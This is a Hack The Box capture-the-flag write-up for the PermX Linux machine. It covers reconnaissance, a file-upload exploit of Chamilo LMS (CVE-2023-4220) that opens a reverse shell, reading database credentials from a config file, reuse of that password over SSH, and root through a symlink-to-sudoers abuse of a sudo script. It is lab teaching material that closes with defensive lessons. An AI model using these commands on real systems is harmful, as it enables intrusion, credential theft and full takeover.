# Hack The Box – PermX Write-up
![](images/1.png)
**Target:** PermX  
**Operating System:** Linux  
**Difficulty:** Easy  

---

## 1. Reconnaissance

### Initial Port Scan

I started by running an Nmap scan to identify the services exposed by the target machine.

**Attacker machine – `iamwhoiam@stp369`**

```bash
nmap -sC -sV -Pn -v 10.10.11.45
```

**Discovered services:**

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10
80/tcp open  http    Apache httpd 2.4.52

Service Info:
OS: Linux
Host: 127.0.1.1
```

The web server redirected requests to `permx.htb`, indicating that the application uses a hostname-based virtual host.

### Configure `/etc/hosts`

To access the website using the discovered hostname, I added an entry to the local hosts file.

```bash
sudo nano /etc/hosts
```

Add:

```text
10.10.11.45    permx.htb
```

Save the file and open the website:

```text
http://permx.htb
```

## 2. Web Enumeration

### Directory Enumeration

I used `dirsearch` to identify publicly accessible directories and files.

```bash
dirsearch -u http://permx.htb/ -x 400,403,404
```

Some interesting results included:

```text
/js          (301)
/css         (301)
/img         (301)
/lib         (301)
/about.html  (200)
/contact.html (200)
/404.html    (200)
/LICENSE.txt (200)
```

The initial scan did not reveal an obvious entry point, so I continued with virtual-host enumeration.

### Subdomain Discovery

I used Wfuzz to identify additional virtual hosts by modifying the HTTP `Host` header.

```bash
wfuzz -c --hc 400,404 -t 200 --hl 9 \
-w subdomains-top1million-110000.txt \
-u http://permx.htb \
-H "Host: FUZZ.permx.htb"
```

The interesting results were:

```text
www     [Status: 200]
lms     [Status: 200]
```

The `lms` subdomain appeared to host another web application.

I added it to `/etc/hosts`:

```text
10.10.11.45    permx.htb lms.permx.htb
```

I could now access:

```text
http://lms.permx.htb
```

### Enumerating the LMS Application

Next, I performed directory fuzzing against the LMS subdomain.

```bash
wfuzz -c --hc 400,404 -t 200 \
-w subdomains-top1million-110000.txt \
-u http://lms.permx.htb/FUZZ
```

Several application directories were discovered:

```text
/main
/app
/src
/documentation
/bin
/plugin
/vendor
/web
```

I then used Gobuster to verify and expand the directory enumeration.

```bash
gobuster dir \
-u http://lms.permx.htb/ \
-w /usr/share/wordlists/dirb/common.txt
```

Relevant results:

```text
/app             (301)
/bin             (301)
/certificates    (301)
/documentation   (301)
/index.php       (200)
/main            (301)
/plugin          (301)
/src             (301)
/vendor          (301)
/web             (301)
```

The application was identified as **Chamilo LMS**.

## 3. Initial Access – CVE-2023-4220

During the investigation, I identified a vulnerability affecting Chamilo LMS: **CVE-2023-4220**.

This vulnerability involves an unrestricted file upload in the BigUpload functionality. It can allow an attacker to upload a malicious PHP file and execute it through the web server.

For this lab, I prepared a PHP reverse-shell file.

The callback IP below is an example. Replace it with your actual HTB VPN address.

**Attacker machine – `iamwhoiam@stp369`**

```bash
ip -br a
```

Prepare the reverse shell with the correct callback IP and listening port.

Start a Netcat listener:

```bash
nc -lvnp 4444
```

In another attacker terminal, upload the PHP file through the vulnerable endpoint:

```bash
curl -F 'bigUploadFile=@reverse_shell.php' \
'http://lms.permx.htb/main/inc/lib/javascript/bigupload/inc/bigUpload.php?action=post-unsupported'
```

After triggering the uploaded PHP file through the corresponding accessible upload location, the reverse connection should reach the listener if the upload and callback are successful.

**Note:** The exact uploaded-file location and triggering URL should be confirmed from the application's response and filesystem behavior.

Once the connection was established, I obtained a shell running as the web server account.

## 4. Extracting Application Credentials

After gaining access, I inspected the Chamilo configuration file.

**Target machine – web shell**

```bash
cat /var/www/chamilo/app/config/configuration.php
```

The configuration contained database connection information, including:

```php
$_configuration['db_user'] = 'chamilo';
$_configuration['db_password'] = '03F6...bkW8';
```

The database password was worth testing against other services because password reuse can sometimes provide a path to a more privileged account.

## 5. SSH Access as `mtz`

I tested the recovered password against the SSH service using the discovered username, `mtz`.

**Attacker machine – `iamwhoiam@stp369`**

```bash
ssh mtz@10.10.11.45
```

Enter the recovered password when prompted.

After successful authentication, I obtained an interactive SSH session as `mtz`.

**Target machine – `mtz@permx`**

```bash
whoami
```

```text
mtz
```

### Retrieve the User Flag

I checked the home directory for the user flag.

```bash
cd ~
ls -la
cat user.txt
```

The user flag was successfully retrieved.

## 6. Privilege Escalation

The next step was to identify commands that the `mtz` account could execute with elevated privileges.

```bash
sudo -l
```

The output showed:

```text
User mtz may run the following commands on permx:

(ALL : ALL) NOPASSWD: /opt/acl.sh
```

This indicated that `/opt/acl.sh` could be executed through sudo without requiring a password.

### Inspecting the Allowed Script

I examined the script to understand how it handled file permissions.

```bash
cat /opt/acl.sh
```

The script's permission-handling behavior could be abused through a symbolic-link target. Instead of modifying an ordinary file, I could make the script operate on `/etc/sudoers`.

### Creating a Symbolic Link

From the `mtz` account, I created a symbolic link pointing to the sudoers file.

```bash
ln -s /etc/sudoers /home/mtz/sudoers
```

I then used the permitted script with the link as its target:

```bash
sudo /opt/acl.sh mtz rwx /home/mtz/sudoers
```

If the script follows the symbolic link without properly validating the target, this changes the permissions of `/etc/sudoers`.

### Obtaining Root Privileges

With the sudoers file writable, I edited it:

```bash
nano /etc/sudoers
```

I added the following entry:

```text
mtz ALL=(ALL:ALL) NOPASSWD: ALL
```

After saving the file, I tested the new sudo permission:

```bash
sudo -l
```

Then switched to the root account:

```bash
sudo su -
```

Verify the current user:

```bash
whoami
```

Expected output:

```text
root
```

## 7. Retrieve the Root Flag

After obtaining root access, I moved to the root directory and listed its contents.

```bash
cd /root
ls -la
```

The root directory contained:

```text
backup
reset.sh
root.txt
```

Finally, I read the root flag:

```bash
cat root.txt
```
![](images/2.png)
The root flag was successfully retrieved.

---

## Conclusion

The PermX machine demonstrated how a vulnerable web application can provide an initial foothold and how weak permission handling in a privileged script can lead to full system compromise.

The attack path was:

1. Nmap scanning to identify SSH and HTTP services.
2. Virtual-host enumeration to discover `lms.permx.htb`.
3. Identification of the Chamilo LMS application.
4. Exploitation of CVE-2023-4220 to obtain initial access.
5. Extraction of application credentials from the configuration file.
6. SSH login as `mtz` using the recovered password.
7. Enumeration of sudo privileges.
8. Abuse of `/opt/acl.sh` and symbolic-link handling to modify sudoers.
9. Privilege escalation to root.

**Key lessons:** Keep web applications updated, restrict file uploads, protect configuration files containing credentials, avoid password reuse, and ensure privileged scripts validate file paths and symbolic links before changing permissions.
